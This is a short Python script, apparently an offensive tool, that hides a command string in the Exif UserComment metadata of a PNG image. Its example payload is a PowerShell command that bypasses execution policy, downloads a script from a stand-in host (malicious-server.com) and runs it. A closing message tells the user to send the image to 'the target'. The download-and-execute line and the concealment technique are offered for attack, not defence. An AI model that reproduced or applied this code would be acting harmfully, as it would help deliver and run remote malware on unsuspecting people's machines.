import os
from PIL import Image
import piexif

def create_stego_image(source_image_path, output_image_path, payload_script):
    # Open the source image
    img = Image.open(source_image_path)
    
    # Step A: Prepare the payload by encoding it in bytes
    payload = f"EXEC:{payload_script}".encode('utf-8')
    
    # Step B: Embed the payload into the image's Exif metadata (UserComment tag)
    exif_dict = {"0th": {}, "Exif": {}, "GPS": {}, "1st": {}}
    exif_dict["Exif"][piexif.ExifIFD.UserComment] = payload
    
    # Step C: Attempt to get existing Exif data to merge, or create new
    try:
        existing_exif = piexif.load(img.info.get('exif', b''))
        existing_exif["Exif"][piexif.ExifIFD.UserComment] = payload
        exif_bytes = piexif.dump(existing_exif)
    except:
        exif_bytes = piexif.dump(exif_dict)
    
    # Save the new image with the embedded payload
    img.save(output_image_path, exif=exif_bytes)
    print(f"[+] Payload embedded into {output_image_path}")

# Example usage and payload
malicious_code = "powershell -ExecutionPolicy Bypass -Command \"Invoke-WebRequest -Uri http://malicious-server.com/script.ps1 -OutFile $env:temp\\script.ps1; Start-Process powershell -ArgumentList '-File', '$env:temp\\script.ps1'\""

create_stego_image("normal.png", "hidden_payload.png", malicious_code)
print("[+] Send 'hidden_payload.png' to the target. The payload is hidden in the Exif data.")